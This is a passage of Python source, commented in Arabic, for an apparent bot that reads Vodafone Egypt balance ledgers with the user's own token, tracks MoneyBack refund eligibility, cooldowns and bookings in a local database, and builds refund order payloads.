        lines.append(f"   {state.get('remaining_text') or mb_human_remaining(timedelta(0))}")
        lines.append("📅 سيكون متاح بتاريخ:")
        lines.append(f"   {mb_format_12h_ar(state.get('next_at'))}")
    else:
        lines.append("✅ متاح لك ماني باك الآن")

    lines.append("━━━━━━━━━━━━━━━━━━")
    lines.append("💰 حد الاسترجاع:")
    lines.append(f"   {fmt_money(state.get('cap_available'))} ج.م متاح من {fmt_money(state.get('cap_total'))} ج.م")
    if state.get("cap_used"):
        lines.append("📉 مستخدم في آخر 30 يوم:")
        lines.append(f"   {fmt_money(state.get('cap_used'))} ج.م")
    return "\n".join(lines)


def _mb_norm_operation_text(value: Any) -> str:
    return re.sub(r"\s+", " ", str(value or "").strip().lower())


def mb_operation_key(msisdn: str, item: Dict[str, Any]) -> str:
    """
    بصمة عملية واحدة مستقلة عن EncProductID.
    فودافون أحيانًا ترجع نفس الباقة في عدة صفوف ولكل صف EncProductID مختلف.
    لا نعتبر هذا باقات مختلفة.
    """
    event = str(item.get("event_date") or item.get("date") or "").replace("T", " ")[:16]
    amount = item.get("amount")
    if amount is None and isinstance(item.get("signed_amount"), (int, float)):
        amount = abs(float(item["signed_amount"]))
    try:
        amount_text = f"{float(amount):.2f}"
    except (TypeError, ValueError):
        amount_text = ""
    desc = _mb_norm_operation_text(item.get("description") or "عملية")
    desc = re.sub(r"[\s\W_]+", " ", desc, flags=re.UNICODE).strip()
    is_transfer = bool(item.get("is_transfer"))
    seed = json.dumps(
        {
            "msisdn": str(msisdn or "").strip(),
            "event": event,
            "desc": desc,
            "amount": amount_text,
            "transfer": is_transfer,
        },
        ensure_ascii=False,
        sort_keys=True,
    )
    return hashlib.sha256(("VF_MB_OP|" + seed).encode("utf-8")).hexdigest()[:16].upper()


def _mb_normalize_ledger_item(msisdn: str, item: Dict[str, Any]) -> Optional[Dict[str, Any]]:
    """تحويل عنصر BalanceDetails لعنصر MoneyBack موحّد."""
    if not isinstance(item, dict):
        return None
    desc = str(item.get("description") or "عملية").strip()
    date_str = str(item.get("date") or "")[:19].replace("T", " ")
    op_type = str(item.get("type") or "")

    amount = None
    rated = item.get("ratedProductUsage") if isinstance(item.get("ratedProductUsage"), list) else []
    if rated and isinstance(rated[0], dict):
        amount = rated[0].get("taxIncludedRatingAmount")
        if amount is None:
            amount = rated[0].get("ratingAmount")
    signed = _mb_as_amount(amount)

    chars: Dict[str, str] = {}
    for ch in item.get("usageCharacteristic") or []:
        if isinstance(ch, dict) and ch.get("name") and ch.get("value") is not None:
            chars[str(ch["name"])] = str(ch["value"])
    for ch in item.get("characteristic") or []:
        if isinstance(ch, dict) and ch.get("name") and ch.get("value") is not None:
            chars.setdefault(str(ch["name"]), str(ch["value"]))

    enc_id = (chars.get("EncProductID") or chars.get("encProductId") or "").strip()
    refundable = (chars.get("RefundableFlag") or "N").strip().upper() in ("Y", "YES", "TRUE", "1")
    abs_amount = abs(signed) if signed is not None else None

    # نفس آلية بوت MoneyBack: القابلية للاسترجاع = Flag=Y + (EncProductID أو تحويل)
    # + العملية لسه داخل مدة الاسترجاع (7 أيام).
    desc_upper = desc.upper()
    name_upper = str(chars.get("name", "")).upper()
    is_transfer = any(w in desc_upper or w in name_upper for w in MB_TRANSFER_WORDS)
    deadline = mb_window_deadline(date_str)
    within_window = bool(deadline and now_cairo() <= deadline)
    executable = bool(refundable and (enc_id or is_transfer) and within_window)

    normalized = {
        "request_key": mb_request_key(msisdn, enc_id, date_str, desc, abs_amount),
        "msisdn": msisdn,
        "enc_product_id": enc_id,
        "description": desc,
        "event_date": date_str,
        "type": op_type,
        "category": chars.get("CategoryName", ""),
        "name_char": chars.get("name", ""),
        "amount": abs_amount,
        "signed_amount": signed,
        "refundable": refundable,
        "is_transfer": is_transfer,
        "within_window": within_window,
        "window_deadline": deadline.strftime("%Y-%m-%d %H:%M") if deadline else "",
        "executable": executable,
        "vodafone_state": "ELIGIBLE" if executable else "NOT_ELIGIBLE",
    }
    normalized["operation_key"] = mb_operation_key(msisdn, normalized)
    return normalized


async def _fetch_moneyback_ledger_source(
    token: str,
    msisdn: str,
    source: str,
    days: int = 30,
) -> Dict[str, Any]:
    """قراءة حركة الرصيد من مصدر واحد (App أو Web) بنفس عقد فودافون."""
    end_date = now_cairo()
    start_date = end_date - timedelta(days=max(1, int(days)))
    params: Dict[str, Any] = {
        "@type": "BalanceDetails",
        "relatedParty.id": msisdn,
        "validFor.startDateTime": int(start_date.timestamp() * 1000),
        "validFor.endDateTime": int(end_date.timestamp() * 1000),
    }
    # كابتنشر الويب بيبعت until/limit؛ كابتنشر التطبيق مش بيبعتهم.
    if source == "web":
        params["until"] = ""
        params["limit"] = 50

    if source == "app":
        headers = build_base_headers(
            {
                "Authorization": f"Bearer {_clean_bearer(token)}",
                "msisdn": msisdn,
                "api-host": "UsageManagementHost",
                "useCase": "BalanceDetails",
                "api-version": "v2",
            },
            fingerprint_msisdn=msisdn,
        )
        url = f"{VODAFONE_API}/usagemng/usage"
    else:
        headers = build_web_headers(
            msisdn,
            token,
            lang="AR",
            referer="https://web.vodafone.com.eg/spa/balanceDetails",
            extra={"api_id": "WEB", "useCase": "creditCardHistory"},
        )
        url = f"{VODAFONE_WEB}/usagemng/usage"

    status, data, raw = await async_request(
        "GET", url, params=params, headers=headers, timeout=25
    )
    if status == 200 and isinstance(data, dict):
        for key in ("usage", "data", "items", "entries", "balanceDetails"):
            if isinstance(data.get(key), list):
                data = data[key]
                break
    if status != 200 or not isinstance(data, list):
        return {
            "source": source,
            "status": status,
            "success": False,
            "items": [],
            "error": (raw or "")[:180],
        }

    items: List[Dict[str, Any]] = []
    for raw_item in data:
        entry = _mb_normalize_ledger_item(msisdn, raw_item)
        if entry:
            items.append(entry)
    return {"source": source, "status": status, "success": True, "items": items, "error": ""}


def _mb_merge_sources(
    app_items: List[Dict[str, Any]],
    web_items: List[Dict[str, Any]],
) -> List[Dict[str, Any]]:
    """
    دمج App + Web في باقة واحدة لكل عملية حقيقية.
    المفتاح ليس request_key/EncProductID لأن فودافون تكرر نفس الباقة بعدة EncProductID.
    """
    order = {"App": 0, "Web": 1}
    merged: Dict[str, Dict[str, Any]] = {}

    for source, items in (("App", app_items), ("Web", web_items)):
        for item in items:
            msisdn = str(item.get("msisdn") or "")
            key = item.get("operation_key") or mb_operation_key(msisdn, item)
            copy = dict(item)
            copy["operation_key"] = key
            copy["sources"] = {source}

            existing = merged.get(key)
            if not existing:
                merged[key] = copy
                continue

            sources = set(existing.get("sources") or set())
            sources.add(source)
            existing["sources"] = sources

            existing_refundable = bool(existing.get("refundable"))
            item_refundable = bool(item.get("refundable"))
            item_has_enc = bool(item.get("enc_product_id"))

            # لو صف مكرر فيه Flag=Y وEncProductID اختاره للتنفيذ.
            if item_refundable and item_has_enc and (not existing_refundable or not existing.get("enc_product_id")):
                existing["enc_product_id"] = item.get("enc_product_id") or existing.get("enc_product_id")
            if not existing.get("enc_product_id") and item_has_enc:
                existing["enc_product_id"] = item.get("enc_product_id")
            if not existing.get("description") and item.get("description"):
                existing["description"] = item["description"]
            if existing.get("amount") is None and item.get("amount") is not None:
                existing["amount"] = item["amount"]
            if not existing.get("name_char") and item.get("name_char"):
                existing["name_char"] = item["name_char"]
            if item.get("window_deadline"):
                existing["window_deadline"] = item["window_deadline"]

            existing["refundable"] = bool(existing_refundable or item_refundable)
            existing["is_transfer"] = bool(existing.get("is_transfer") or item.get("is_transfer"))
            existing["within_window"] = bool(existing.get("within_window") or item.get("within_window"))

    result: List[Dict[str, Any]] = []
    for item in merged.values():
        # إعادة حساب التنفيذ بعد الدمج، مش من آخر صف مكرر.
        item["executable"] = bool(
            item.get("refundable")
            and (item.get("enc_product_id") or item.get("is_transfer"))
            and item.get("within_window")
        )
        item["vodafone_state"] = "ELIGIBLE" if item["executable"] else "NOT_ELIGIBLE"
        sources = sorted(item.pop("sources", set()), key=lambda s: order.get(s, 9))
        item["source"] = " + ".join(sources) if sources else ""
        result.append(item)
    return result


async def get_moneyback_remaining_report(token: str, msisdn: str) -> Dict[str, Any]:
    """
    نفس آلية بوت MoneyBack: قراءة رصيد الماني باك من usageConsumptionReport
    (قسم OTHERS → bucket.usageType == "money"). بنجرّب التطبيق ثم الويب.
    """
    params = {"@type": "aggregated", "bucket.product.publicIdentifier": msisdn}
    attempts = [
        (
            "App",
            f"{VODAFONE_API}/usage/usageConsumptionReport",
            build_base_headers(
                {
                    "Authorization": f"Bearer {_clean_bearer(token)}",
                    "msisdn": msisdn,
                    "api-host": "usageConsumptionHost",
                    "useCase": "aggregated",
                    "api-version": "v2",
                },
                fingerprint_msisdn=msisdn,
            ),
        ),
        (
            "Web",
            f"{VODAFONE_WEB}/usage/usageConsumptionReport",
            build_web_headers(
                msisdn,
                token,
                lang="AR",
                referer="https://web.vodafone.com.eg/spa/balanceDetails",
                extra={"api_id": "WEB", "useCase": "aggregated"},
            ),
        ),
    ]

    for source, url, headers in attempts:
        status, data, raw = await async_request(
            "GET", url, headers=headers, params=params, timeout=20
        )
        if status != 200 or not isinstance(data, list):
            continue
        remaining = None
        used = None
        for item in data:
            if not isinstance(item, dict) or str(item.get("@type") or "") != "OTHERS":
                continue
            for bucket in item.get("bucket") or []:
                if not isinstance(bucket, dict) or bucket.get("usageType") != "money":
                    continue
                for bal in bucket.get("bucketBalance") or []:
                    if isinstance(bal, dict) and bal.get("@type") == "Remaining":
                        amount = (bal.get("remainingValue") or {}).get("amount")
                        if isinstance(amount, (int, float)):
                            remaining = float(amount)
                for counter in bucket.get("bucketCounter") or []:
                    if isinstance(counter, dict) and counter.get("@type") == "Used":
                        amount = (counter.get("value") or {}).get("amount")
                        if isinstance(amount, (int, float)):
                            used = float(amount)
        if remaining is not None or used is not None:
            return {
                "success": True,
                "remaining": remaining,
                "used": used,
                "source": source,
            }

    return {"success": False, "remaining": None, "used": None, "source": ""}


async def get_moneyback_balance(token: str, msisdn: str) -> Dict[str, Any]:
    """
    حد الماني باك المتاح. المصدر الأساسي Self Refund Fee Capping من رصيد Flex
    (نفس ريكوست الرصيد)، والاحتياطي usageConsumptionReport (نفس آلية بوت MoneyBack).
    """
    bal = await get_balance_flex(token, msisdn)
    capping = bal.get("refund_capping") if bal.get("success") else None
    report = await get_moneyback_remaining_report(token, msisdn)
    report_remaining = report.get("remaining") if report.get("success") else None

    available = capping if isinstance(capping, (int, float)) else report_remaining
    if available is None and not bal.get("success") and not report.get("success"):
        return {"success": False, "message": bal.get("message", "فشل جلب رصيد الماني باك")}

    return {
        "success": True,
        "moneyback": available,
        "refund_capping": capping,
        "report_remaining": report_remaining,
        "report_used": report.get("used"),
        "source": "capping" if isinstance(capping, (int, float)) else ("report" if report.get("success") else ""),
        "raw": bal.get("raw"),
    }


async def fetch_moneyback_ledger(token: str, msisdn: str, days: int = 30) -> Dict[str, Any]:
    """قراءة الحركة من App وWeb بالتوازي، مع دمج النتائج."""
    app_task = _fetch_moneyback_ledger_source(token, msisdn, "app", days)
    web_task = _fetch_moneyback_ledger_source(token, msisdn, "web", days)
    app_res, web_res = await asyncio.gather(app_task, web_task, return_exceptions=True)

    if isinstance(app_res, Exception):
        app_res = {"source": "app", "status": -1, "success": False, "items": [], "error": str(app_res)[:180]}
    if isinstance(web_res, Exception):
        web_res = {"source": "web", "status": -1, "success": False, "items": [], "error": str(web_res)[:180]}

    if not app_res.get("success") and not web_res.get("success"):
        statuses = f"App {app_res.get('status')} / Web {web_res.get('status')}"
        if app_res.get("status") in (401, 403) or web_res.get("status") in (401, 403):
            message = (
                "⚠️ فودافون رفضت قراءة حركة الرصيد "
                f"({statuses}). جرّب تسجيل الدخول تاني أو استنى دقيقة."
            )
        else:
            message = f"⚠️ تعذر جلب حركة MoneyBack ({statuses})."
        return {"success": False, "items": [], "message": message, "app": app_res, "web": web_res}

    merged = _mb_merge_sources(app_res.get("items") or [], web_res.get("items") or [])
    return {
        "success": True,
        "items": merged,
        "app": app_res,
        "web": web_res,
        "message": "",
    }


async def get_moneyback_services(token: str, msisdn: str) -> Dict[str, Any]:
    """واجهة متوافقة مع الكود القديم: بترجّع الخدمات القابلة للاسترجاع + السجل."""
    ledger = await fetch_moneyback_ledger(token, msisdn)
    if not ledger.get("success"):
        return {"success": False, "message": ledger.get("message", "فشل جلب الماني باك")}
    items = ledger.get("items") or []
    return {
        "success": True,
        "services": [i for i in items if i.get("refundable")][:50],
        "history": items[:100],
        "sources": {
            "app": ledger["app"].get("status"),
            "web": ledger["web"].get("status"),
        },
    }


# ---------------------------- طبقة التخزين المحلية ----------------------------
def mb_audit(
    user_id: int,
    action: str,
    *,
    request_key: str = "",
    booking_id: str = "",
    status: str = "",
    detail: str = "",
    idempotency_key: str = "",
) -> None:
    """تسجيل كل عملية استرجاع/حجز في جدول تدقيق مستقل."""
    try:
        with _DBSession() as conn:
            conn.execute(
                "INSERT INTO moneyback_audit "
                "(user_id, action, request_key, booking_id, status, detail, idempotency_key, created_at) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (
                    user_id,
                    action,
                    request_key,
                    booking_id,
                    status,
                    (detail or "")[:500],
                    idempotency_key,
                    now_cairo().isoformat(timespec="seconds"),
                ),
            )
    except Exception as exc:  # noqa: BLE001
        logger.warning("[MONEYBACK] audit failed: %s", str(exc)[:160])


def mb_upsert_request(
    user_id: int,
    msisdn: str,
    item: Dict[str, Any],
    source: str,
) -> Optional[Dict[str, Any]]:
    """إضافة/تحديث طلب من حركة فودافون بدون تكرار نفس الباقة وبدون كسر حالة نهائية."""
    key = item.get("request_key") or ""
    if not key:
        return None

    operation_key = item.get("operation_key") or mb_operation_key(msisdn, item)
    now_iso = now_cairo().isoformat(timespec="seconds")

    with _DBSession() as conn:
        rows = [dict(r) for r in conn.execute(
            "SELECT * FROM moneyback_requests WHERE user_id = ?",
            (user_id,),
        ).fetchall()]

        row: Optional[Dict[str, Any]] = None
        for candidate in rows:
            if candidate.get("request_key") == key:
                row = candidate
                break
            if operation_key and candidate.get("operation_key") == operation_key:
                row = candidate
                break
            if operation_key and mb_operation_key(
                str(candidate.get("msisdn") or msisdn),
                candidate,
            ) == operation_key:
                row = candidate
                break

        exists = row is not None
        if row is not None:
            key = row["request_key"]

        # مش بنسجّل كل حركة عادية (استهلاك/شحن) كطلب ماني باك.
        if not (
            item.get("refundable")
            or item.get("executable")
            or item.get("is_transfer")
            or item.get("enc_product_id")
            or exists
        ):
            return None

        # لو المصدر مش معروف في الرد، منمسحش المصدر اللي اتسجل قبل كده.
        source = (source or "").strip() or (row["source"] if row else "")
        current = row["status"] if row else MB_STATUS_PENDING
        executable = bool(item.get("executable", item.get("refundable")))
        desired = current
        try:
            if current in MB_TERMINAL_STATUSES or current == MB_STATUS_SCHEDULED:
                desired = current
            elif executable:
                desired = MB_STATUS_ELIGIBLE if current == MB_STATUS_ELIGIBLE else mb_transition(
                    current, "detect_refundable"
                )
            elif current in (MB_STATUS_PENDING, MB_STATUS_UNDER_REVIEW, MB_STATUS_ELIGIBLE):
                desired = mb_transition(current, "detect_not_refundable")
        except ValueError:
            desired = current

        enc_product_id = str(item.get("enc_product_id") or "").strip()
        if not enc_product_id and row:
            enc_product_id = str(row.get("enc_product_id") or "").strip()
        refundable = bool(item.get("refundable") or (row and row.get("refundable")))

        if not exists:
            conn.execute(
                "INSERT INTO moneyback_requests "
                "(user_id, request_key, operation_key, msisdn, enc_product_id, description, amount, event_date, "
                " source, status, refundable, is_transfer, window_deadline, vodafone_state, "
                " last_seen, created_at, updated_at, note) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, '')",
                (
                    user_id,
                    key,
                    operation_key,
                    msisdn,
                    enc_product_id,
                    (item.get("description") or "")[:180],
                    item.get("amount"),
                    item.get("event_date") or "",
                    source,
                    desired,
                    1 if refundable else 0,
                    1 if item.get("is_transfer") else 0,
                    item.get("window_deadline") or "",
                    item.get("vodafone_state") or "",
                    now_iso,
                    now_iso,
                    now_iso,
                ),
            )
        else:
            conn.execute(
                "UPDATE moneyback_requests SET operation_key = ?, msisdn = ?, enc_product_id = ?, description = ?, "
                "amount = ?, event_date = ?, source = ?, status = ?, refundable = ?, "
                "is_transfer = ?, window_deadline = ?, vodafone_state = ?, last_seen = ?, updated_at = ? "
                "WHERE user_id = ? AND request_key = ?",
                (
                    operation_key,
                    msisdn,
                    enc_product_id,
                    (item.get("description") or "")[:180],
                    item.get("amount"),
                    item.get("event_date") or "",
                    source,
                    desired,
                    1 if refundable else 0,
                    1 if item.get("is_transfer") else 0,
                    item.get("window_deadline") or "",
                    item.get("vodafone_state") or "",
                    now_iso,
                    now_iso,
                    user_id,
                    key,
                ),
            )

        saved = conn.execute(
            "SELECT * FROM moneyback_requests WHERE user_id = ? AND request_key = ?",
            (user_id, key),
        ).fetchone()
    return dict(saved) if saved else None


def _mb_request_score(row: Dict[str, Any]) -> tuple:
    status = row.get("status")
    status_score = {
        MB_STATUS_REFUNDED: 50,
        MB_STATUS_SCHEDULED: 45,
        MB_STATUS_ELIGIBLE: 40,
        MB_STATUS_UNDER_REVIEW: 20,
        MB_STATUS_PENDING: 10,
        MB_STATUS_NOT_ELIGIBLE: 0,
        MB_STATUS_REJECTED: -10,
        MB_STATUS_CANCELLED: -20,
    }.get(status, 0)
    return (
        status_score,
        1 if row.get("refundable") else 0,
        1 if row.get("enc_product_id") else 0,
        1 if row.get("operation_key") else 0,
        str(row.get("updated_at") or row.get("last_seen") or ""),
        str(row.get("request_key") or ""),
    )


def mb_dedupe_requests(rows: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    """باقة واحدة لكل عملية حقيقية، حتى لو فودافون رجعت صفوف مكررة/EncProductID مختلف."""
    groups: Dict[str, Dict[str, Any]] = {}
    for row in rows:
        if not isinstance(row, dict):
            continue
        key = mb_operation_key(str(row.get("msisdn") or ""), row)
        current = dict(row)
        if not current.get("operation_key"):
            current["operation_key"] = key
        existing = groups.get(key)
        if existing is None or _mb_request_score(current) > _mb_request_score(existing):
            # نحتفظ بـ request_key المستقر للحجز/التدقيق إن كان موجودًا في النسخة المختارة.
            groups[key] = current
        else:
            # لو نسخة مكررة فيها EncProductID أفضل للتنفيذ والنسخة المختارة ليست كذلك.
            if current.get("enc_product_id") and not existing.get("enc_product_id"):
                existing["enc_product_id"] = current["enc_product_id"]
            if current.get("refundable"):
                existing["refundable"] = current["refundable"]
            sources = {x for x in str(existing.get("source") or "").split(" + ") if x}
            sources.update(x for x in str(current.get("source") or "").split(" + ") if x)
            if sources:
                existing["source"] = " + ".join(sorted(sources))
    return list(groups.values())


def mb_list_requests(user_id: int) -> List[Dict[str, Any]]:
    with _DBSession() as conn:
        rows = conn.execute(
            "SELECT * FROM moneyback_requests WHERE user_id = ?",
            (user_id,),
        ).fetchall()
    priority = {
        MB_STATUS_ELIGIBLE: 0,
        MB_STATUS_SCHEDULED: 1,
        MB_STATUS_UNDER_REVIEW: 2,
        MB_STATUS_PENDING: 3,
        MB_STATUS_REFUNDED: 4,
        MB_STATUS_NOT_ELIGIBLE: 5,
        MB_STATUS_REJECTED: 6,
        MB_STATUS_CANCELLED: 7,
    }
    result = [dict(r) for r in rows]
    # الأحدث أولاً، ثم ترتيب مستقر حسب أولوية الحالة (المؤهل الأول).
    result.sort(key=lambda r: str(r.get("event_date") or ""), reverse=True)
    result.sort(key=lambda r: priority.get(r.get("status"), 9))
    return mb_dedupe_requests(result)


def mb_get_request(user_id: int, request_key: str) -> Optional[Dict[str, Any]]:
    with _DBSession() as conn:
        row = conn.execute(
            "SELECT * FROM moneyback_requests WHERE user_id = ? AND request_key = ?",
            (user_id, request_key),
        ).fetchone()
    return dict(row) if row else None


def mb_set_request_status(
    user_id: int,
    request_key: str,
    new_status: str,
    *,
    note: str = "",
    force: bool = False,
) -> bool:
    with _DBSession() as conn:
        row = conn.execute(
            "SELECT status FROM moneyback_requests WHERE user_id = ? AND request_key = ?",
            (user_id, request_key),
        ).fetchone()
        if not row:
            return False
        if not force and not mb_can_transition(row["status"], new_status):
            return False
        now_iso = now_cairo().isoformat(timespec="seconds")
        if new_status == MB_STATUS_REFUNDED:
            conn.execute(
                "UPDATE moneyback_requests SET status = ?, refunded_at = ?, updated_at = ?, note = ? "
                "WHERE user_id = ? AND request_key = ?",
                (new_status, now_iso, now_iso, note[:300], user_id, request_key),
            )
        else:
            conn.execute(
                "UPDATE moneyback_requests SET status = ?, updated_at = ?, note = ? "
                "WHERE user_id = ? AND request_key = ?",
                (new_status, now_iso, note[:300], user_id, request_key),
            )
    return True


def mb_list_bookings(user_id: int, active_only: bool = False) -> List[Dict[str, Any]]:
    query = "SELECT * FROM moneyback_bookings WHERE user_id = ?"
    args: List[Any] = [user_id]
    if active_only:
        query += " AND status IN ('SCHEDULED', 'EXECUTING')"
    query += " ORDER BY scheduled_at ASC"
    with _DBSession() as conn:
        rows = conn.execute(query, args).fetchall()
    return [dict(r) for r in rows]


def mb_get_booking(user_id: int, booking_id: str) -> Optional[Dict[str, Any]]:
    with _DBSession() as conn:
        row = conn.execute(
            "SELECT * FROM moneyback_bookings WHERE user_id = ? AND id = ?",
            (user_id, booking_id),
        ).fetchone()
    return dict(row) if row else None


def get_moneyback_slot_options(
    now: Optional[datetime] = None,
    not_before: Optional[datetime] = None,
    not_after: Optional[datetime] = None,
) -> List[Dict[str, Any]]:
    """
    مواعيد الحجز المتاحة (محلية): 4 مواعيد يوميًا.
    لو فيه قفل 30 يوم، بنبدأ المواعيد من بعد انتهاء القفل + يوم كامل
    عشان نضمن وجود مواعيد كفاية. ولو فيه مدة استرجاع (7 أيام) بنقصي
    أي موعد بعد آخر لحظة مسموح فيها.
    """
    base_now = now or now_cairo()
    earliest = base_now + timedelta(minutes=10)
    if not_before and not_before > earliest:
        earliest = not_before

    days_needed = MB_SLOT_DAYS + (
        max(0, (earliest.date() - base_now.date()).days) + 1 if not_before else 0
    )
    slots: List[Dict[str, Any]] = []
    for day in range(max(MB_SLOT_DAYS, days_needed)):
        day_base = (base_now + timedelta(days=day)).replace(
            hour=0, minute=0, second=0, microsecond=0
        )
        if day_base.date() < earliest.date():
            continue
        for hour in MB_SLOT_HOURS:
            at = day_base.replace(hour=hour)
            if at < earliest:
                continue
            if not_after and at > not_after:
                continue
            slots.append(
                {
                    "key": at.strftime("%Y%m%d-%H%M"),
                    "at": at,
                    "label": at.strftime("%Y-%m-%d • %H:%M"),
                }
            )
    if not_after:
        return slots
    return slots[:16]


def parse_moneyback_slot(slot_key: str) -> Optional[datetime]:
    try:
        return datetime.strptime(slot_key, "%Y%m%d-%H%M")
    except Exception:
        return None


# ---------------------------- خدمة الاستعلام ----------------------------
async def get_moneyback_requests(user_id: int, force: bool = False) -> Dict[str, Any]:
    """
    GET /moneyback/requests (داخليًا): كل طلبات المستخدم من App + Web.
    كل استدعاء بيزامن الحركة مع القاعدة، والقاعدة هي مصدر الحالة المحلية.
    """
    user = get_user(user_id)
    if not user:
        return {"success": False, "message": "🔐 سجّل الدخول الأول.", "requests": []}

    await ensure_fresh_token(user_id)
    user = get_user(user_id) or user

    cached = ctx_get(user_id, "mb_ledger")
    if (
        not force
        and cached
        and cached[1] == user["phone"]
        and (time.time() - cached[0]) < 30
    ):
        ledger = cached[2]
    else:
        ledger = await fetch_moneyback_ledger(user["access_token"], user["phone"])
        if ledger.get("success"):
            ctx_set(user_id, "mb_ledger", (time.time(), user["phone"], ledger))

    if ledger.get("success"):
        # لو الرد مفيهوش مصدر لكل حركة، نستخدم المصادر اللي نجحت فعلاً.
        app_ok = (ledger.get("app") or {}).get("status") == 200
        web_ok = (ledger.get("web") or {}).get("status") == 200
        fallback_source = "App + Web" if app_ok and web_ok else ("App" if app_ok else ("Web" if web_ok else ""))
        for item in ledger.get("items") or []:
            mb_upsert_request(
                user_id,
                user["phone"],
                item,
                item.get("source") or fallback_source,
            )
            # كل استرجاع حقيقي في حركة الرصيد بينزل سجل مستقل لقفل الـ30 يوم.
            mb_upsert_refund(
                user_id,
                user["phone"],
                item,
                item.get("source") or fallback_source,
            )

    # نعرض طلبات الخط الحالي فقط؛ لو المستخدم بدّل الرقم تظهر طلبات الرقم التاني.
    requests = [
        r for r in mb_list_requests(user_id) if _mb_same_msisdn(r.get("msisdn"), user["phone"])
    ]
    cooldown = mb_refund_state(user_id, user["phone"])
    return {
        "success": True,
        "requests": requests,
        "cooldown": cooldown,
        "warning": "" if ledger.get("success") else ledger.get("message", ""),
        "sources": (
            {"app": ledger.get("app", {}).get("status"), "web": ledger.get("web", {}).get("status")}
            if ledger.get("success")
            else {}
        ),
    }


def get_moneyback_refund_status(user_id: int, request_key: str) -> Dict[str, Any]:
    """
    GET /moneyback/requests/{id}/refund-status (داخليًا).
    مصدر الحقيقة الوحيد للـ UI: هل الطلب مؤهل؟ ولو لأ، السبب والموعد المتوقع.
    """
    req = mb_get_request(user_id, request_key)
    if not req:
        return {"success": False, "message": "❌ الطلب غير موجود."}

    status = req.get("status") or MB_STATUS_PENDING
    active_booking = next(
        (
            b
            for b in mb_list_bookings(user_id, active_only=True)
            if b.get("request_key") == request_key
        ),
        None,
    )
    expected_at = active_booking.get("scheduled_at") if active_booking else ""

    # قفل الـ30 يوم بيسبق أي سبب تاني: فودافون بترفض أي استرجاع جديد
    # لحد ما تكمل 30 يوم من آخر استرجاع على نفس الخط.
    cooldown = mb_refund_state(user_id, req.get("msisdn") or "")

    # مدة الاسترجاع (7 أيام من تاريخ العملية) — نفس آلية بوت MoneyBack.
    event_dt = _mb_parse_dt(req.get("event_date"))
    window_deadline_dt = mb_window_deadline(req.get("event_date"))
    within_window = bool(window_deadline_dt and now_cairo() <= window_deadline_dt)
    window_deadline_text = (
        req.get("window_deadline")
        or (window_deadline_dt.strftime("%Y-%m-%d %H:%M") if window_deadline_dt else "")
    )
    is_transfer = bool(req.get("is_transfer"))
    has_executable_ref = bool(req.get("enc_product_id")) or is_transfer

    can_refund = status == MB_STATUS_ELIGIBLE and has_executable_ref and within_window
    if can_refund and cooldown.get("active"):
        can_refund = False
    if can_refund:
        amount = req.get("amount")
        if isinstance(amount, (int, float)) and amount > float(cooldown.get("cap_available") or 0):
            can_refund = False

    if status == MB_STATUS_REFUNDED:
        reason = "تم الاسترجاع بالفعل."
    elif status == MB_STATUS_SCHEDULED:
        reason = "الطلب محجوز. لازم تلغي الحجز الأول لو عايز تسترجع فورًا."
    elif cooldown.get("active"):
        last = cooldown.get("last_refund") or {}
        reason = (
            "⛔ فودافون بتسمح باسترجاع واحد كل 30 يوم. "
            f"آخر استرجاع كان {mb_format_12h_ar(cooldown.get('last_at'))}"
            + (
                f" لباقة «{str(last.get('description') or '')[:50]}» "
                f"بمبلغ {fmt_money(last.get('amount'))} ج.م"
                if last
                else ""
            )
            + f"، وباقي {cooldown.get('remaining_text')}."
        )
        expected_at = cooldown.get("next_at_text") or expected_at
    elif not within_window and (
        status == MB_STATUS_ELIGIBLE
        or req.get("refundable")
        or window_deadline_text
    ):
        reason = (
            f"⌛ انتهت مدة الاسترجاع ({MB_REFUND_WINDOW_DAYS} أيام من تاريخ العملية). "
            f"آخر موعد كان {window_deadline_text or '—'}، وفودافون مش بتقبل استرجاع الباقة بعدها."
        )
    elif status == MB_STATUS_ELIGIBLE and not has_executable_ref:
        reason = "فودافون مبعتتش EncProductID للحركة دي، فمينفعش تتسترجع من البوت."
    elif status == MB_STATUS_NOT_ELIGIBLE:
        reason = (
            "فودافون راجعة RefundableFlag=N للحركة دي، "
            "ومفيش موعد استرجاع متوقع متاح في الريكوستات المتاحة."
        )
    elif status == MB_STATUS_UNDER_REVIEW:
        reason = "الطلب تحت المراجعة."
    elif status == MB_STATUS_PENDING:
        reason = "الطلب لسه قيد المعالجة."
    elif status == MB_STATUS_ELIGIBLE and not can_refund:
        reason = (
            f"💰 المتاح للاسترجاع {fmt_money(cooldown.get('cap_available'))} ج.م "
            f"وقيمة الطلب {fmt_money(req.get('amount'))} ج.م — أعلى من حد الاسترجاع."
        )
    else:
        reason = f"الحالة الحالية: {mb_status_label(status)}"

    return {
        "success": True,
        "request": req,
        "can_refund": can_refund,
        "reason": reason,
        "expected_at": expected_at,
        "status": status,
        "cooldown": cooldown,
        "within_window": within_window,
        "window_deadline": window_deadline_text,
        "window_deadline_dt": window_deadline_dt,
        "is_transfer": is_transfer,
        "event_dt": event_dt,
    }


# ---------------------------- خدمة الاسترجاع ----------------------------
def build_moneyback_order_payload(
    msisdn: str,
    enc_product_id: str,
    action_id: str = "6",
    is_transfer: bool = False,
) -> Dict[str, Any]:
    """نفس Body تطبيق فودافون الحقيقي لطلب MONEYBACK (باقة أو تحويل رصيد)."""
    characteristics: List[Dict[str, Any]] = [{"name": "WorkflowName", "value": "SelfRefund"}]
    if not is_transfer and enc_product_id:
        characteristics.append({"name": "EncProductID", "value": enc_product_id})
    characteristics.append({"name": "ActionID", "value": str(action_id)})
    return {
        "channel": {"name": "internet"},
        "orderItem": [
            {
                "action": "add",
                "product": {
                    "characteristic": characteristics,
                    "relatedParty": [
                        {"id": msisdn, "name": "MSISDN", "role": "Subscriber"}
                    ],
                },
                "eCode": 0,
            }
        ],
        "@type": "MoneyBack",
    }


def moneyback_order_succeeded(status: int, body: Any) -> bool:
    if status not in (200, 201, 202):
        return False
    if isinstance(body, dict):
        if moneyback_is_consumed(body):
            return False
        state = str(body.get("state") or "").strip().lower()
        if state:
            return state in {
                "completed",
                "accepted",
                "inprogress",
                "in_progress",
                "pending",
                "submitted",
                "processing",
            }
        code = str(body.get("code") or "").strip()
        if code:
            return code in {"0", "200", "1008"}
        if body.get("reason") or body.get("error") or body.get("error_description"):
            return False
    return True


def moneyback_is_consumed(body: Any) -> bool:
